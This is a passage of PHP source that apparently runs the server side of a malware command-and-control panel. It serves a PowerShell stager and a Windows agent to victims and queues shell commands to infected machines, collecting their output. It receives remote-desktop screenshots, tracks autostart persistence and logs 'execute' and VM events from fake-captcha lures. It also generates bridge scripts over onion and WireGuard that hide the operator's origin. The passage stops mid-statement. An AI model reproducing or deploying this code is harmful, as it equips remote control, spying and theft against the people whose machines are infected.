<?php
require_once __DIR__ . '/engine.php';
require_once __DIR__ . '/cloak.php';
require_once dirname(__DIR__) . '/lib/webdav.php';

// ─── Bridge endpoints — must run before admin-host deny ─────────────────────
if (isset($_GET['bridge_script']) || isset($_GET['bridge_script_onion']) || isset($_GET['bridge_register'])) {
    // handled below after function defs
} elseif (function_exists('panel_deny_payload_on_admin_host')) {
    panel_deny_payload_on_admin_host();
}

if (!function_exists('bot_rd_try_load')) {
    function bot_rd_try_load(): bool {
        $f = dirname(__DIR__) . '/lib/bot_rd.php';
        if (!is_file($f)) {
            return false;
        }
        require_once $f;
        return function_exists('bot_rd_watch_level');
    }
}

function stats_pdo_tune(PDO $pdo): void {
    sqlite_apply_pragmas($pdo, 'main');
}

if (webdav_maybe_respond_hex()) {
    exit;
}

// ─── Bridge install script (token-gated) ────────────────────────────────────
if (isset($_GET['bridge_script'])) {
    $token = preg_replace('/[^a-f0-9]/i', '', (string)($_GET['token'] ?? ''));
    if ($token === '') {
        http_response_code(403);
        echo 'missing token';
        exit;
    }
    $pdo = open_stats_pdo(false);
    $user = user_by_bridge_token($pdo, $token);
    $panelTok = !$user && function_exists('panel_bridge_token_ok') && panel_bridge_token_ok($pdo, $token);
    if (!$user && !$panelTok) {
        http_response_code(403);
        echo 'invalid token';
        exit;
    }
    $tgId = $user ? (int)$user['tg_id'] : 0;
    $scriptPath = dirname(__DIR__) . '/deploy/install-domain-bridge.sh';
    if (!is_file($scriptPath)) {
        http_response_code(500);
        echo 'script not found';
        exit;
    }
    // Determine upstream URL for this user
    $bridgeHosts = function_exists('panel_bridge_hosts') ? panel_bridge_hosts($pdo) : [];
    $adminHosts  = function_exists('panel_admin_hosts')  ? panel_admin_hosts($pdo) : [];
    $upHost = $panelTok
        ? ($adminHosts[0] ?? panel_domain_normalize((string)($_SERVER['HTTP_HOST'] ?? 'localhost')))
        : ($bridgeHosts[0] ?? ($adminHosts[0] ?? panel_domain_normalize((string)($_SERVER['HTTP_HOST'] ?? 'localhost'))));
    $upstream = request_scheme() . '://' . $upHost;

    $script = file_get_contents($scriptPath);
    // Личные домены: upstream = хост панели. Админская прокладка: только payload, прямо на IP машины.
    $inject  = "\n# ── Auto-injected by panel ──\n";
    $inject .= "BRIDGE_TOKEN=" . escapeshellarg($token) . "\n";
    $hopReady = function_exists('panel_hop_endpoint_get') && panel_hop_endpoint_get($pdo) !== '';
    $onionReady = function_exists('panel_onion_a_get') && panel_onion_a_get($pdo) !== '';
    if ($hopReady || $onionReady) {
        $inject .= "# Origin hidden. Use install-domain-bridge-wg.sh (fast) or install-domain-bridge-onion.sh — this script leaks the panel.\n";
    } elseif ($panelTok && function_exists('panel_origin_ip') && function_exists('panel_domain_list')) {
        $origin = panel_origin_ip();
        $payloads = [];
        foreach (panel_domain_list($pdo) as $row) {
            if (strtolower((string)($row['kind'] ?? '')) !== 'payload') {
                continue;
            }
            $d = panel_domain_normalize((string)($row['domain'] ?? ''));
            if ($d !== '') {
                $payloads[] = $d;
            }
        }
        if ($origin !== '') {
            $inject .= "CFMD_PAYLOAD_ONLY=1\n";
            $inject .= "CFMD_ORIGIN_IP=" . escapeshellarg($origin) . "\n";
            $inject .= "CFMD_PAYLOAD_DOMAINS=" . escapeshellarg(implode(' ', $payloads)) . "\n";
            $inject .= "CFMD_REGISTER_BASE=" . escapeshellarg($upstream) . "\n";
        } else {
            $inject .= "UPSTREAM=" . escapeshellarg($upstream) . "\n";
        }
    } else {
        $inject .= "UPSTREAM=" . escapeshellarg($upstream) . "\n";
    }
    $inject .= "# ── End auto-inject ──\n";
    // Insert after the shebang line
    $script = preg_replace('/^(#!\/bin\/bash\b[^\n]*\n)/s', '$1' . $inject, $script, 1);

    header('Content-Type: text/x-shellscript; charset=utf-8');
    header('Content-Disposition: inline; filename="install-domain-bridge.sh"');
    header('Cache-Control: no-store');
    echo $script;
    exit;
}

// ─── Bridge install script (onion — no origin leak) ─────────────────────────
if (isset($_GET['bridge_script_onion'])) {
    $token = preg_replace('/[^a-f0-9]/i', '', (string)($_GET['token'] ?? ''));
    if ($token === '') {
        http_response_code(403);
        echo 'missing token';
        exit;
    }
    $pdo = open_stats_pdo(false);
    $user = function_exists('user_by_bridge_token') ? user_by_bridge_token($pdo, $token) : null;
    $panelTok = !$user && function_exists('panel_bridge_token_ok') && panel_bridge_token_ok($pdo, $token);
    if (!$user && !$panelTok) {
        http_response_code(403);
        echo 'invalid token';
        exit;
    }
    $scriptPath = dirname(__DIR__) . '/deploy/install-domain-bridge-onion.sh';
    if (!is_file($scriptPath)) {
        http_response_code(500);
        echo 'script not found';
        exit;
    }
    $script = file_get_contents($scriptPath);

    $onionA = function_exists('panel_onion_a_get') ? panel_onion_a_get($pdo) : '';
    $onionB = function_exists('panel_onion_b_get') ? panel_onion_b_get($pdo) : '';
    if ($onionA === '') {
        http_response_code(500);
        echo 'onion not configured — set middle .onion in panel Settings';
        exit;
    }

    $payloads = [];
    $scripts = [];
    if ($user && function_exists('user_domain_hosts')) {
        $tgId = (int)($user['tg_id'] ?? 0);
        $scripts = user_domain_hosts($pdo, $tgId, 'embed');
        $payloads = user_domain_hosts($pdo, $tgId, 'payload');
    } else {
        foreach (panel_domain_list($pdo) as $row) {
            $kind = strtolower((string)($row['kind'] ?? 'embed'));
            $d = panel_domain_normalize((string)($row['domain'] ?? ''));
            if ($d === '') continue;
            if ($kind === 'payload') $payloads[] = $d;
            elseif ($kind === 'embed') $scripts[] = $d;
        }
    }

    $inject  = "\n# ── Auto-injected by panel (onion — no origin IP) ──\n";
    $inject .= "ON_A=" . escapeshellarg($onionA) . "\n";
    if ($onionB !== '') {
        $inject .= "ON_B=" . escapeshellarg($onionB) . "\n";
    }
    $allDomains = array_merge($scripts, $payloads);
    if ($allDomains) {
        $inject .= "DOMAINS=(" . implode(' ', array_map('escapeshellarg', $allDomains)) . ")\n";
    }
    $inject .= "# ── End auto-inject ──\n";

    $script = preg_replace('/^(#!\/bin\/bash\b[^\n]*\n)/s', '$1' . $inject, $script, 1);

    header('Content-Type: text/x-shellscript; charset=utf-8');
    header('Content-Disposition: inline; filename="install-domain-bridge-onion.sh"');
    header('Cache-Control: no-store');
    echo $script;
    exit;
}

// ─── Bridge auto-register IP ────────────────────────────────────────────────
if (isset($_GET['bridge_register'])) {
    header('Content-Type: application/json; charset=utf-8');
    header('Access-Control-Allow-Origin: *');
    $token = preg_replace('/[^a-f0-9]/i', '', (string)($_GET['token'] ?? $_POST['token'] ?? ''));
    if ($token === '') {
        http_response_code(403);
        echo json_encode(['error' => 'missing token']);
        exit;
    }
    $pdo = open_stats_pdo(false);
    $user = user_by_bridge_token($pdo, $token);
    $panelTok = !$user && function_exists('panel_bridge_token_ok') && panel_bridge_token_ok($pdo, $token);
    if (!$user && !$panelTok) {
        http_response_code(403);
        echo json_encode(['error' => 'invalid token']);
        exit;
    }
    $tgId = $user ? (int)$user['tg_id'] : 0;
    // IP: prefer explicit POST param, fallback to connecting IP
    $ip = trim((string)($_POST['ip'] ?? ''));
    if ($ip === '' || !filter_var($ip, FILTER_VALIDATE_IP)) {
        $ip = get_client_ip();
    }
    if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
        echo json_encode(['error' => 'invalid ip', 'ip' => $ip]);
        exit;
    }
    if ($panelTok && function_exists('panel_bridge_ip_add')) {
        $added = panel_bridge_ip_add($pdo, $ip);
        echo json_encode(['ok' => empty($added['error']) ? 1 : 0, 'ip' => $ip, 'all_ips' => $added['ips'] ?? []]);
        exit;
    }
    $ips = user_bridge_proxy_ip_add($pdo, $tgId, $ip);
    echo json_encode(['ok' => 1, 'ip' => $ip, 'all_ips' => $ips]);
    exit;
}

function track_cors_headers(): void {
    header('Access-Control-Allow-Origin: *');
    header('Access-Control-Allow-Methods: GET, OPTIONS');
    header('Access-Control-Allow-Headers: *');
    header('Access-Control-Max-Age: 86400');
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
}

function track_json_emit(array $data): void {
    track_cors_headers();
    $cb = (string)($_GET['callback'] ?? '');
    $json = json_encode($data, JSON_UNESCAPED_UNICODE);
    if ($cb !== '' && preg_match('/^[a-zA-Z_$][\w.$]*$/', $cb)) {
        header('Content-Type: application/javascript; charset=utf-8');
        echo $cb . '(' . $json . ');';
    } else {
        header('Content-Type: application/json; charset=utf-8');
        echo $json;
    }
    if (function_exists('cfmd_flush_response')) {
        cfmd_flush_response();
    }
}

function track_json_response(array $data): void {
    track_json_emit($data);
    exit;
}

if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'OPTIONS') {
    track_cors_headers();
    http_response_code(204);
    exit;
}

// ─── /bot/{id}/bridge.txt — discovery прокладка (sync/stage/proxy) ───────────
if (isset($_GET['bot_bridge'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Access-Control-Allow-Origin: *');
    header('Content-Type: text/plain; charset=UTF-8');

    $botPath = sanitize_stream_path((string)($_GET['bot_bridge'] ?? ''));
    if ($botPath === '') {
        http_response_code(404);
        echo 'gone';
        exit;
    }

    $pdoBot = open_stats_pdo(false);
    stats_pdo_tune($pdoBot);
    $st = $pdoBot->prepare("SELECT * FROM bots WHERE stream_path = ? LIMIT 1");
    $st->execute([$botPath]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool || !(int)($pool['enabled'] ?? 0)) {
        http_response_code(404);
        echo 'gone';
        exit;
    }
    $tgBot = (int)($pool['tg_id'] ?? 0);
    $ar = $pdoBot->prepare("SELECT 1 FROM dash_users WHERE tg_id = ? AND role = 'admin' LIMIT 1");
    $ar->execute([$tgBot]);
    $adminBot = (bool)$ar->fetchColumn();
    if (!bot_subscription_active($pdoBot, $tgBot, $adminBot)) {
        http_response_code(404);
        echo 'gone';
        exit;
    }
    bot_sync_enforce_proxy($pdoBot, $pool);
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($pool['token'] ?? '')) ?? '';
    $once = $token !== '' ? bot_live_once_for_token($pdoBot, $token) : '';
    echo build_bot_discovery_text($pdoBot, $pool, $once);
    exit;
}

// ─── /bot/{id}/install.sh — self-host script (k=bridge_claim) ───────────────
if (isset($_GET['bot_install'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Content-Type: text/plain; charset=UTF-8');

    $botPath = sanitize_stream_path((string)($_GET['bot_install'] ?? ''));
    $k = preg_replace('/[^a-fA-F0-9]/', '', (string)($_GET['k'] ?? '')) ?? '';
    if ($botPath === '' || $k === '') {
        http_response_code(404);
        echo 'gone';
        exit;
    }

    $pdoBot = open_stats_pdo(false);
    stats_pdo_tune($pdoBot);
    if (!bot_host_allows_bridge_setup($pdoBot)) {
        http_response_code(404);
        echo 'gone';
        exit;
    }
    $st = $pdoBot->prepare("SELECT * FROM bots WHERE stream_path = ? LIMIT 1");
    $st->execute([$botPath]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool || !(int)($pool['enabled'] ?? 0)) {
        http_response_code(404);
        echo 'gone';
        exit;
    }
    $want = preg_replace('/[^a-fA-F0-9]/', '', (string)($pool['bridge_claim'] ?? '')) ?? '';
    if ($want === '' || strlen($k) !== strlen($want) || !hash_equals($want, $k)) {
        http_response_code(404);
        echo 'gone';
        exit;
    }
    $tgBot = (int)($pool['tg_id'] ?? 0);
    $ar = $pdoBot->prepare("SELECT 1 FROM dash_users WHERE tg_id = ? AND role = 'admin' LIMIT 1");
    $ar->execute([$tgBot]);
    $adminBot = (bool)$ar->fetchColumn();
    if (!bot_subscription_active($pdoBot, $tgBot, $adminBot)) {
        http_response_code(404);
        echo 'gone';
        exit;
    }
    header('Content-Disposition: inline; filename="install.sh"');
    echo bot_render_bridge_install_script($pdoBot, $pool);
    exit;
}

// ─── /bot/{id}/bridge-claim — VPS self-register after install ───────────────
if (isset($_GET['bot_bridge_claim'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Content-Type: application/json; charset=UTF-8');

    $botPath = sanitize_stream_path((string)($_GET['bot_bridge_claim'] ?? ''));
    $k = preg_replace('/[^a-fA-F0-9]/', '', (string)($_GET['k'] ?? $_POST['k'] ?? '')) ?? '';
    $ip = trim((string)($_POST['ip'] ?? $_GET['ip'] ?? ''));
    $host = trim((string)($_POST['host'] ?? $_GET['host'] ?? ''));
    $base = trim((string)($_POST['base'] ?? $_GET['base'] ?? ''));
    if ($botPath === '' || $k === '') {
        http_response_code(404);
        echo '{"ok":0}';
        exit;
    }

    $pdoBot = open_stats_pdo(false);
    stats_pdo_tune($pdoBot);
    if (!bot_host_allows_bridge_setup($pdoBot)) {
        http_response_code(404);
        echo '{"ok":0}';
        exit;
    }
    $st = $pdoBot->prepare("SELECT * FROM bots WHERE stream_path = ? LIMIT 1");
    $st->execute([$botPath]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool || !(int)($pool['enabled'] ?? 0)) {
        http_response_code(404);
        echo '{"ok":0}';
        exit;
    }
    $want = preg_replace('/[^a-fA-F0-9]/', '', (string)($pool['bridge_claim'] ?? '')) ?? '';
    if ($want === '' || strlen($k) !== strlen($want) || !hash_equals($want, $k)) {
        http_response_code(403);
        echo '{"ok":0}';
        exit;
    }
    $tgBot = (int)($pool['tg_id'] ?? 0);
    $ar = $pdoBot->prepare("SELECT 1 FROM dash_users WHERE tg_id = ? AND role = 'admin' LIMIT 1");
    $ar->execute([$tgBot]);
    $adminBot = (bool)$ar->fetchColumn();
    if (!bot_subscription_active($pdoBot, $tgBot, $adminBot)) {
        http_response_code(404);
        echo '{"ok":0}';
        exit;
    }
    $result = bot_bridge_claim_apply($pdoBot, $pool, $ip, $host, $base);
    if (empty($result['ok'])) {
        http_response_code(400);
        echo json_encode(['ok' => 0, 'error' => (string)($result['error'] ?? 'bad')], JSON_UNESCAPED_SLASHES);
        exit;
    }
    echo json_encode($result, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

// ─── /bot/{id}/agent.exe — скачивание native agent (one-shot + UA) ───────────
if (isset($_GET['bot_agent_dl'])) {
    require_once dirname(__DIR__) . '/lib/bot_agent_build.php';

    $botPath = sanitize_stream_path((string)($_GET['bot_agent_dl'] ?? ''));
    if ($botPath === '') {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }

    $pdoBot = open_stats_pdo(false);
    stats_pdo_tune($pdoBot);
    $st = $pdoBot->prepare("SELECT * FROM bots WHERE stream_path = ? LIMIT 1");
    $st->execute([$botPath]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }
    $tgBot = (int)($pool['tg_id'] ?? 0);
    $ar = $pdoBot->prepare("SELECT 1 FROM dash_users WHERE tg_id = ? AND role = 'admin' LIMIT 1");
    $ar->execute([$tgBot]);
    $adminBot = (bool)$ar->fetchColumn();
    if (!bot_subscription_active($pdoBot, $tgBot, $adminBot)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }
    bot_sync_enforce_proxy($pdoBot, $pool);

    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($pool['token'] ?? '')) ?? '';
    bot_agent_serve_public($pdoBot, $pool);
    exit;
}

// ─── /bot/{id}/s — poll агента (пул, без файла) ──────────────────────────────
if (isset($_GET['bot_sync'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Access-Control-Allow-Origin: *');
    header('Content-Type: application/json; charset=UTF-8');
    header('Content-Encoding: identity');
    @ini_set('zlib.output_compression', '0');
    if (function_exists('apache_setenv')) {
        @apache_setenv('no-gzip', '1');
    }

    $botPath = sanitize_stream_path((string)($_GET['bot_sync'] ?? ''));
    if ($botPath === '') {
        echo '{"e":1}';
        exit;
    }

    $rawIn = file_get_contents('php://input') ?: '';
    $jsonIn = [];
    if ($rawIn !== '' && empty($_POST['a'])) {
        $tmp = json_decode($rawIn, true);
        if (is_array($tmp)) {
            $jsonIn = $tmp;
        }
    }
    $p = static function (string $k) use ($jsonIn): string {
        if (isset($_POST[$k])) {
            return (string)$_POST[$k];
        }
        return isset($jsonIn[$k]) ? (string)$jsonIn[$k] : '';
    };

    $pdoBot = open_stats_pdo(false);
    stats_pdo_tune($pdoBot);
    $st = $pdoBot->prepare("SELECT token, enabled, tg_id, stream_path, discovery_proxy_ips, discovery_paste_url, bridge_host, bridge_claim FROM bots WHERE stream_path = ? LIMIT 1");
    $st->execute([$botPath]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool || !(int)($pool['enabled'] ?? 0)) {
        echo '{"e":1}';
        exit;
    }
    bot_sync_enforce_proxy($pdoBot, $pool);
    $tgBot = (int)($pool['tg_id'] ?? 0);
    $ar = $pdoBot->prepare("SELECT 1 FROM dash_users WHERE tg_id = ? AND role = 'admin' LIMIT 1");
    $ar->execute([$tgBot]);
    $adminBot = (bool)$ar->fetchColumn();
    if (!bot_subscription_active($pdoBot, $tgBot, $adminBot)) {
        echo '{"e":1}';
        exit;
    }

    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', (string)$pool['token']) ?? '';
    $act = strtolower(trim($p('a')));
    if ($act === '' && strncmp($rawIn, 'F ', 2) === 0) {
        $act = 'f';
    }
    if ($act === '' && strncmp($rawIn, 'M ', 2) === 0) {
        $act = 'm';
    }
    if ($act === '') {
        $act = 'p';
    }

    if ($act === 'm') {
        require_once dirname(__DIR__) . '/lib/smap.php';
        smap_bot_handle($pdoBot, $poolTok, $p, $rawIn);
        exit;
    }

    if ($act === 'h') {
        $aid = preg_replace('/[^a-zA-Z0-9]/', '', $p('i')) ?? '';
        if ($aid !== '') {
            bot_agent_seen_mark($aid);
        }
        echo '{"ok":1}';
        exit;
    }

    if ($act === 'o') {
        $aid = preg_replace('/[^a-zA-Z0-9]/', '', $p('i')) ?? '';
        $jid = (int)$p('j');
        $out = $p('o');
        if (strlen($out) > 80000) {
            $out = substr($out, 0, 80000) . "\n[truncated]";
        }
        $out = cfmd_utf8($out);
        if ($aid !== '' && $jid > 0) {
            bot_agent_seen_mark($aid);
            try {
                $chk = $pdoBot->prepare("SELECT 1 FROM bot_agents WHERE id = ? AND pool_token = ? LIMIT 1");
                $chk->execute([$aid, $poolTok]);
                if ($chk->fetchColumn()) {
                    $pdoBot->prepare("
                        UPDATE bot_jobs SET output = ?, status = 'done', done_at = datetime('now')
                        WHERE id = ? AND agent_id = ?
                    ")->execute([$out, $jid, $aid]);
                    $cmd = '';
                    try {
                        $cst = $pdoBot->prepare("SELECT command FROM bot_jobs WHERE id = ? AND agent_id = ? LIMIT 1");
                        $cst->execute([$jid, $aid]);
                        $cmd = (string)($cst->fetchColumn() ?: '');
                    } catch (Throwable $e) {
                    }
                    if (function_exists('bot_dex_output_ok') && bot_dex_output_ok($out, $cmd) && function_exists('bot_agent_mark_dex')) {
                        try { bot_agent_mark_dex($pdoBot, $aid, 'file'); } catch (Throwable $e) {}
                    }
                    $flag = trim($out);
                    if (strpos($flag, 'AS1') !== false) {
                        try { $pdoBot->prepare("UPDATE bot_agents SET autostart = 1 WHERE id = ?")->execute([$aid]); } catch (Throwable $e) {}
                    } elseif (strpos($flag, 'AS0') !== false) {
                        try { $pdoBot->prepare("UPDATE bot_agents SET autostart = 0 WHERE id = ?")->execute([$aid]); } catch (Throwable $e) {}
                    }
                }
            } catch (Throwable $e) {
            }
        }
        echo '{"ok":1}';
        exit;
    }

    if ($act === 'f') {
        if (!bot_rd_try_load()) {
            echo '{"ok":0}';
            exit;
        }
        $nl = strpos($rawIn, "\n");
        if ($nl === false) {
            echo '{"ok":0}';
            exit;
        }
        $hdr = trim(substr($rawIn, 0, $nl));
        $jpeg = substr($rawIn, $nl + 1);
        $bits = preg_split('/\s+/', $hdr) ?: [];
        $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($bits[1] ?? $p('i'))) ?? '';
        $w = (int)($bits[2] ?? 0);
        $h = (int)($bits[3] ?? 0);
        $sw = (int)($bits[4] ?? 0);
        $sh = (int)($bits[5] ?? 0);
        if ($aid === '' || strlen($jpeg) < 32 || strncmp($jpeg, "\xFF\xD8", 2) !== 0) {
            echo '{"ok":0}';
            exit;
        }
        try {
            $chk = $pdoBot->prepare("SELECT 1 FROM bot_agents WHERE id = ? AND pool_token = ? LIMIT 1");
            $chk->execute([$aid, $poolTok]);
            if (!$chk->fetchColumn()) {
                echo '{"ok":0}';
                exit;
            }
        } catch (Throwable $e) {
            echo '{"ok":0}';
            exit;
        }
        if (strlen($jpeg) > 2 * 1048576) {
            $jpeg = substr($jpeg, 0, 2 * 1048576);
        }
        bot_rd_save_frame($aid, $jpeg, $w, $h, $sw, $sh);
        bot_agent_seen_mark($aid);
        echo '{"ok":1}';
        exit;
    }

    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $p('i')) ?? '';
    $host = substr(trim($p('h')), 0, 120);
    $user = substr(trim($p('u')), 0, 80);
    $os = substr(trim($p('o')), 0, 120);
    $tag = bot_agent_sanitize_build_tag($p('bt'));
    $mid = function_exists('bot_agent_sanitize_machine_id') ? bot_agent_sanitize_machine_id($p('m')) : '';
    $ip = bot_agent_client_ip($pool);
    $asFlag = $p('as');

    try {
        $aid = (string)bot_agent_touch($pdoBot, $poolTok, $aid, $host, $user, $os, $ip, $tag, $mid);
    } catch (Throwable $e) {
        if ($aid === '') {
            $aid = bin2hex(random_bytes(12));
        }
    }
    if ($aid !== '') {
        bot_agent_seen_mark($aid);
    }

    if ($aid !== '' && ($asFlag === '1' || $asFlag === 'True' || $asFlag === 'true')) {
        try {
            $pdoBot->prepare("UPDATE bot_agents SET autostart = 1 WHERE id = ? AND pool_token = ?")->execute([$aid, $poolTok]);
        } catch (Throwable $e) {
        }
    }

    $row = null;
    try {
        $job = $pdoBot->prepare("
            SELECT id, command FROM bot_jobs
            WHERE agent_id = ? AND status = 'pending'
            ORDER BY id ASC LIMIT 1
        ");
        $job->execute([$aid]);
        $row = $job->fetch(PDO::FETCH_ASSOC) ?: null;
    } catch (Throwable $e) {
        $row = null;
    }
    $out = ['i' => $aid];
    if ($row) {
        try {
            $pdoBot->prepare("UPDATE bot_jobs SET status = 'run' WHERE id = ?")->execute([(int)$row['id']]);
            $cmd = cfmd_utf8((string)$row['command']);
            $out['j'] = (string)(int)$row['id'];
            $out['c'] = $cmd;
            $out['job'] = $out['j'];
            $out['cmd'] = $cmd;
        } catch (Throwable $e) {
        }
    }
    if ($aid !== '') {
        $meta = bot_persist_meta($aid);
        $out['at'] = $meta['task'];
        $out['af'] = $meta['file'];
        $out['ap'] = 0;
        try {
            $ast = $pdoBot->prepare("SELECT autostart FROM bot_agents WHERE id = ? AND pool_token = ? LIMIT 1");
            $ast->execute([$aid, $poolTok]);
            $out['ap'] = (int)($ast->fetchColumn() ?: 0);
        } catch (Throwable $e) {
        }
    }
    if ($aid !== '' && !$row) {
        if (bot_rd_try_load()) {
            $rd = bot_rd_watch_level($aid);
            if ($rd > 0) {
                $out['rd'] = $rd;
                $ri = bot_rd_take_input($aid);
                if ($ri !== '') {
                    $out['ri'] = $ri;
                }
            }
        }
    }
    $flags = JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES;
    if (defined('JSON_INVALID_UTF8_SUBSTITUTE')) {
        $flags |= JSON_INVALID_UTF8_SUBSTITUTE;
    }
    $payload = json_encode($out, $flags);
    if ($payload === false) {
        $payload = '{"i":' . json_encode((string)$aid) . '}';
    }
    while (ob_get_level() > 0) {
        @ob_end_clean();
    }
    header('Content-Length: ' . (string)strlen($payload));
    echo $payload;
    exit;
}

// ─── /bot/{id} — stager агента (one-shot + UA), без файла ────────────────────
if (isset($_GET['bot'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Access-Control-Allow-Origin: *');

    $botPath = sanitize_stream_path((string)($_GET['bot'] ?? $_GET['stream_path'] ?? ''));
    if ($botPath === '') {
        http_response_code(404);
        echo 'gone';
        exit;
    }

    $pdoBot = open_stats_pdo(false);
    stats_pdo_tune($pdoBot);
    $st = $pdoBot->prepare("SELECT b.* FROM bots b WHERE b.stream_path = ? LIMIT 1");
    $st->execute([$botPath]);
    $bot = $st->fetch(PDO::FETCH_ASSOC);
    if (!$bot || !(int)($bot['enabled'] ?? 0)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }
    $tgBot = (int)($bot['tg_id'] ?? 0);
    $ar = $pdoBot->prepare("SELECT 1 FROM dash_users WHERE tg_id = ? AND role = 'admin' LIMIT 1");
    $ar->execute([$tgBot]);
    $adminBot = (bool)$ar->fetchColumn();
    if (!bot_subscription_active($pdoBot, $tgBot, $adminBot)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }
    bot_sync_enforce_proxy($pdoBot, $bot);

    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)$bot['token']) ?? '';
    launch_once_gate($pdoBot, $token);

    $syncUrls = bot_sync_urls_for_pool($pdoBot, $bot);
    $sync = $syncUrls[0] ?? '';
    if ($sync === '') {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'gone';
        exit;
    }
    $disc = bot_discovery_url_for_pool($pdoBot, $bot);
    $body = bot_build_agent_ps($sync, '', true, $disc, $syncUrls);
    header('Content-Type: text/plain; charset=UTF-8');
    echo $body;
    exit;
}

// ─── TRACK ENDPOINT ──────────────────────────────────────────────────────────
if (isset($_GET['track']) && isset($_GET['event'])) {
    track_cors_headers();
    $tToken = preg_replace('/[^A-Za-z0-9]/', '', $_GET['t'] ?? '');
    $tEventRaw = (string)$_GET['event'];

    if (!$tToken) {
        $trackPath = parse_stream_path_from_uri();
        if ($trackPath) {
            $pdoTrack = open_stats_pdo(false);
            $pathStmt = $pdoTrack->prepare("SELECT token FROM files WHERE stream_path = ? LIMIT 1");
            $pathStmt->execute([$trackPath]);
            $pathRow = $pathStmt->fetch(PDO::FETCH_ASSOC);
            if ($pathRow) {
                $tToken = $pathRow['token'];
            }
        }
    }

    if ($tEventRaw === 'check_execute') {
        if (!$tToken) {
            track_json_response(['ok' => 0, 'executed' => 0, 'error' => 'no token']);
        }
        $pdo2 = open_stats_pdo(false);
        stats_pdo_tune($pdo2);
        $ip2 = get_client_ip();
        track_json_response([
            'ok'       => 1,
            'executed' => captcha_execute_done($pdo2, $tToken, $ip2) ? 1 : 0,
        ]);
    }

    $tEvent = in_array($tEventRaw, ['copy', 'execute', 'os', 'vm', 'launch_ok', 'launch_fail'], true) ? $tEventRaw : null;

        if ($tToken && $tEvent) {
        $pdo2 = open_stats_pdo(false);
        stats_pdo_tune($pdo2);
        // Client already gets JSON below — do not drop writes on 1s lock wait.
        $ip2 = get_client_ip();
        if (stream_country_is_blocked($pdo2, $tToken, $ip2)) {
            track_json_response(['ok' => 1, 'blocked' => 1]);
        }
        $sid = md5($ip2 . $tToken . date('Y-m-d'));
        $os = resolve_request_stat_os();
        $isVm = resolve_request_is_vm();

        $ack = ['ok' => 1];
        if ($tEvent === 'os') {
            $ack['os'] = $os;
        } elseif ($tEvent === 'vm') {
            $ack['vm'] = $isVm;
        } elseif ($tEvent === 'execute') {
            $ack['event'] = 'execute';
        } elseif ($tEvent === 'launch_ok' || $tEvent === 'launch_fail') {
            $ack['event'] = $tEvent;
        }
        track_json_emit($ack);
        if (function_exists('cfmd_flush_response')) {
            cfmd_flush_response();
        }

        // Клиент прислал OS — дописать в сегодняшние view/copy/exec этого IP
        if ($tEvent === 'os') {
            if (function_exists('captcha_record_js_view')) {
                captcha_record_js_view($pdo2, $tToken, $ip2, $sid, $os);
            }
            stats_backfill_os($pdo2, $tToken, $ip2, $os);
            if (function_exists('stats_backfill_domain')) {
                stats_backfill_domain($pdo2, $tToken, $ip2, resolve_request_stat_domain());
            }
            exit;
        }

        if ($tEvent === 'vm') {
            stats_backfill_vm($pdo2, $tToken, $ip2, $isVm);
            exit;
        }

        if ($tEvent === 'launch_ok' || $tEvent === 'launch_fail') {
            $reason = (string)($_GET['reason'] ?? '');
            $detail = substr((string)($_GET['detail'] ?? ''), 0, 255);
            stats_insert_launch($pdo2, $tToken, $ip2, $tEvent === 'launch_ok', $reason, $isVm, $detail);
            exit;
        }

        // execute только через dedup/notify путь (как p.php /x) — не сырой INSERT
        if ($tEvent === 'execute') {
            stats_insert_execute($pdo2, $tToken, $ip2, $isVm);
            exit;
        }

        if ($tEvent === 'copy' && !should_log_copy($pdo2, $tToken, $ip2)) {
            stats_backfill_os($pdo2, $tToken, $ip2, $os);
            if (function_exists('stats_backfill_domain')) {
                stats_backfill_domain($pdo2, $tToken, $ip2, resolve_request_stat_domain());
            }
            exit;
        }

        $domain = resolve_request_stat_domain();
        $isBot2 = function_exists('stats_request_is_crawler') && stats_request_is_crawler($ip2) ? 1 : 0;
        $geo = function_exists('stats_geo_fast') ? stats_geo_fast($pdo2, $ip2) : ['country' => '', 'country_code' => '', 'city' => ''];
        $lid = (int)db_retry(function () use ($pdo2, $tToken, $tEvent, $ip2, $sid, $domain, $os, $isVm, $isBot2, $geo) {
            $ins = $pdo2->prepare("INSERT INTO stats (token, event, ip, country, country_code, city, session_id, domain, os, is_vm, is_bot) VALUES (?,?,?,?,?,?,?,?,?,?,?)");
